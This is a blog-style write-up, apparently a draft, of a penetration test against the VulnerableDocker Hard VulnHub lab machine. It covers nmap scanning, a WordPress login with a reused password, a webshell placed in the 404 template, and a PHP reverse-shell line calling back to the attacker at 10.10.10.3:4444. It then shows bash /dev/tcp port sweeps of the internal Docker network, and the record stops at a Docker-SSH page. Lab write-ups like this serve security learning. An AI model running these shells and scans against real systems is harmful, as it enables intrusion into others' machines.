+++
date = '2026-12-12T22:06:16+08:00'
draft = true
title = '[VulnHub靶机]VulnerableDocker Hard渗透记录'
+++

目标与Easy难度一致

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.34

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ sudo arp-scan -l
[sudo] kali 的密码：
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.34     00:0c:29:68:39:e4       VMware, Inc.
10.10.10.254    00:50:56:fb:04:87       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.063 seconds (124.09 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ nmap -Pn -sT --min-rate 10000 -p- 10.10.10.34
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-12 22:10 +0800
Nmap scan report for 10.10.10.34
Host is up (0.00063s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT     STATE SERVICE
22/tcp   open  ssh
8000/tcp open  http-alt

Nmap done: 1 IP address (1 host up) scanned in 2.58 seconds
```

详细扫描, 注意到8000端口运行着WordPress

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ nmap -Pn -sT -sV -sC -O -p22,8000,1 10.10.10.34
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-12 22:11 +0800
Nmap scan report for 10.10.10.34
Host is up (0.00096s latency).

PORT     STATE  SERVICE VERSION
1/tcp    closed tcpmux
22/tcp   open   ssh     OpenSSH 6.6p1 Ubuntu 2ubuntu1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   1024 45:13:08:81:70:6d:46:c3:50:ed:3c:ab:ae:d6:e1:85 (DSA)
|   2048 4c:e7:2b:01:52:16:1d:5c:6b:09:9d:3d:4b:bb:79:90 (RSA)
|   256 cc:2f:62:71:4c:ea:6c:a6:d8:a7:4f:eb:82:2a:22:ba (ECDSA)
|_  256 73:bf:b4:d6:ad:51:e3:99:26:29:b7:42:e3:ff:c3:81 (ED25519)
8000/tcp open   http    Apache httpd 2.4.10 ((Debian))
|_http-generator: WordPress 4.8.35
|_http-title: NotSoEasy Docker &#8211; Just another WordPress site
| http-robots.txt: 1 disallowed entry
|_/wp-admin/
|_http-server-header: Apache/2.4.10 (Debian)
|_http-open-proxy: Proxy might be redirecting requests
MAC Address: 00:0C:29:68:39:E4 (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/12%OT=22%CT=1%CU=39794%PV=Y%DS=1%DC=D%G=Y%M=000C29
OS:%TM=6B1D562C%P=x86_64-pc-linux-gnu)SEQ(SP=100%GCD=1%ISR=109%TI=Z%CI=I%TS
OS:=8)SEQ(SP=101%GCD=1%ISR=107%TI=Z%CI=I%TS=8)SEQ(SP=102%GCD=1%ISR=108%TI=Z
OS:%CI=I%TS=8)SEQ(SP=107%GCD=1%ISR=107%TI=Z%CI=I%II=I%TS=8)SEQ(SP=FD%GCD=1%
OS:ISR=10B%TI=Z%CI=I%TS=8)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT11NW7
OS:%O4=M5B4ST11NW7%O5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=7120%W2=7120%W3=7120%W
OS:4=7120%W5=7120%W6=7120)ECN(R=Y%DF=Y%T=40%W=7210%O=M5B4NNSNW7%CC=Y%Q=)T1(
OS:R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S
OS:=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1
OS:C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%DF=Y
OS:%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%
OS:RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 26.24 seconds
```

漏洞扫描, 注意到枚举到一个用户名`bob`

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ nmap -Pn --script=vuln -p22,8000 10.10.10.34
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-12 22:12 +0800
Nmap scan report for 10.10.10.34
Host is up (0.00050s latency).

PORT     STATE SERVICE
22/tcp   open  ssh
8000/tcp open  http-alt
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=10.10.10.34
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://10.10.10.34:8000/%5C%22
|     Form id: search-form-6b1d566ad0309
|     Form action: http://10.10.10.34:8000/
|
|     Path: http://10.10.10.34:8000/page/2/%5C%22
|     Form id: search-form-6b1d56810f3e0
|     Form action: http://10.10.10.34:8000/
|
|     Path: http://10.10.10.34:8000/wp-includes/js/t.value%7D%7D%7D,e)d.addEventListener(%22message%22,d.wp.receiveEmbedMessage,!1),l.addEventListener(%22DOMContentLoaded%22,t,!1),d.addEventListener(%22load%22,t,!1);function
|     Form id: search-form-6b1d5681c06e1
|_    Form action: http://10.10.10.34:8000/
| http-aspnet-debug:
|_  status: DEBUG is enabled
| http-wordpress-users:
| Username found: bob
|_Search stopped at ID #25. Increase the upper limit if necessary with 'http-wordpress-users.limit'
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum:
|   /blog/: Blog
|   /wp-login.php: Possible admin folder
|   /wp-json: Possible admin folder
|   /atom/: RSS or Atom feed
|   /rss/: RSS or Atom feed
|   /robots.txt: Robots file
|   /readme.html: Wordpress version: 2
|   /: WordPress version: 4.8.35
|   ?feed=rss2: Wordpress version: 4.8.35
|   /feed: Wordpress version: 4.8.35
|   /feed/: Wordpress version: 4.8.35
|   /feed/rss2: Wordpress version: 4.8.35
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.
|   /wp-login.php: Wordpress login page.
|   /wp-admin/upgrade.php: Wordpress login page.
|   /readme.html: Interesting, a readme.
|   /0/: Potentially interesting folder
|   /contact/: Potentially interesting folder
|_  /home/: Potentially interesting folder
|_http-sql-injection: ERROR: Script execution failed (use -d to debug)
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
MAC Address: 00:0C:29:68:39:E4 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 179.22 seconds
```

## WordPress渗透

访问8000端口, 与Easy难度的样子一致

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Hard/8000%E7%AB%AF%E5%8F%A3.png)

合理怀疑密码与Easy难度一样, 尝试用`Welcome1`作为密码登录后台, 果然成功了  
依旧在Drafts发现flag1

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Hard/flag1.png)

向404页面注入Webshell

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Hard/%E6%B3%A8%E5%85%A5webshell.png)

访问`http://10.10.10.34:8000/abc?cmd=whoami`, 成功RCE

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/VulnerableDocker-Hard/RCE.png)

攻击机开启监听, 尝试反弹shell, 发现不行, 那么就直接注入反弹shell代码

```php
system("/bin/bash -c '/bin/bash -i >&/dev/tcp/10.10.10.3/4444 0>&1'");
```

再访问`http://10.10.10.34:8000/abc`, 即可获得shell, hostname为十六进制字符串代表这极有可能处于容器之中

```shell
┌──(kali㉿kali)-[~/VulnerableDocker-Hard]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.34] 55077
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
www-data@8f4bca8ef241:/var/www/html$
```

## Docker逃逸

查看当前ip

```shell
ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default 
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
7: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default 
    link/ether 02:42:ac:12:00:03 brd ff:ff:ff:ff:ff:ff
    inet 172.18.0.3/16 scope global eth0
       valid_lft forever preferred_lft forever
```

使用ping命令探测内网存活主机, 发现4个

```shell
www-data@8f4bca8ef241:/$ for i in {1..10}; do ping -c 1 172.18.0.$i; done | grep icmp_seq
64 bytes from 172.18.0.1: icmp_seq=0 ttl=64 time=0.113 ms
64 bytes from 172.18.0.2: icmp_seq=0 ttl=64 time=0.050 ms
64 bytes from 172.18.0.3: icmp_seq=0 ttl=64 time=0.045 ms
64 bytes from 172.18.0.4: icmp_seq=0 ttl=64 time=0.149 ms
```

靶机无nc, 无nmap, 无python, 那就利用bash的伪设备特性探测内网其它主机开放端口

```shell
www-data@8f4bca8ef241:/$ for i in {1..65535}; do (echo < /dev/tcp/172.18.0.1/$i) &>/dev/null && printf "\n[+] The Open Port is: %d\n" "$i"; done    

[+] The Open Port is: 22

[+] The Open Port is: 8000
www-data@8f4bca8ef241:/$ for i in {1..65535}; do (echo < /dev/tcp/172.18.0.2/$i) &>/dev/null && printf "[+] The Open Port is: %d\n" "$i"; done          
[+] The Open Port is: 3306
www-data@8f4bca8ef241:/$ for i in {1..65535}; do (echo < /dev/tcp/172.18.0.3/$i) &>/dev/null && printf "[+] The Open Port is: %d\n" "$i"; done          
[+] The Open Port is: 80
[+] The Open Port is: 56902
www-data@8f4bca8ef241:/$ for i in {1..65535}; do (echo < /dev/tcp/172.18.0.4/$i) &>/dev/null && printf "[+] The Open Port is: %d\n" "$i"; done        
[+] The Open Port is: 22
[+] The Open Port is: 8022
```

容器里有curl, 使用它逐个访问, 最后发现172.18.0.4:8022返回html文本, 其title为Docker-SSH

```shell
www-data@8f4bca8ef241:/$ curl http://172.18.0.4:8022/
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  2103  100  2103    0     0  30130      0 --:--:-- --:--:-- --:--:-- 32859
<!DOCTYPE html>                                                                                                                                                        
<html style="height:100%; !important;">                                                                                                                                
<head>                                                                                                                                                                 
  <title>Docker-SSH</title>                                                                                                                                            
  <script src="/js/jquery-1.11.3.min.js"></script>                                                                                                                     
  <script src="/js/term.js"></script>                                                                                                                                  
  <link rel="stylesheet" href="/css/term.css" type="text/css" />             
</head>
```
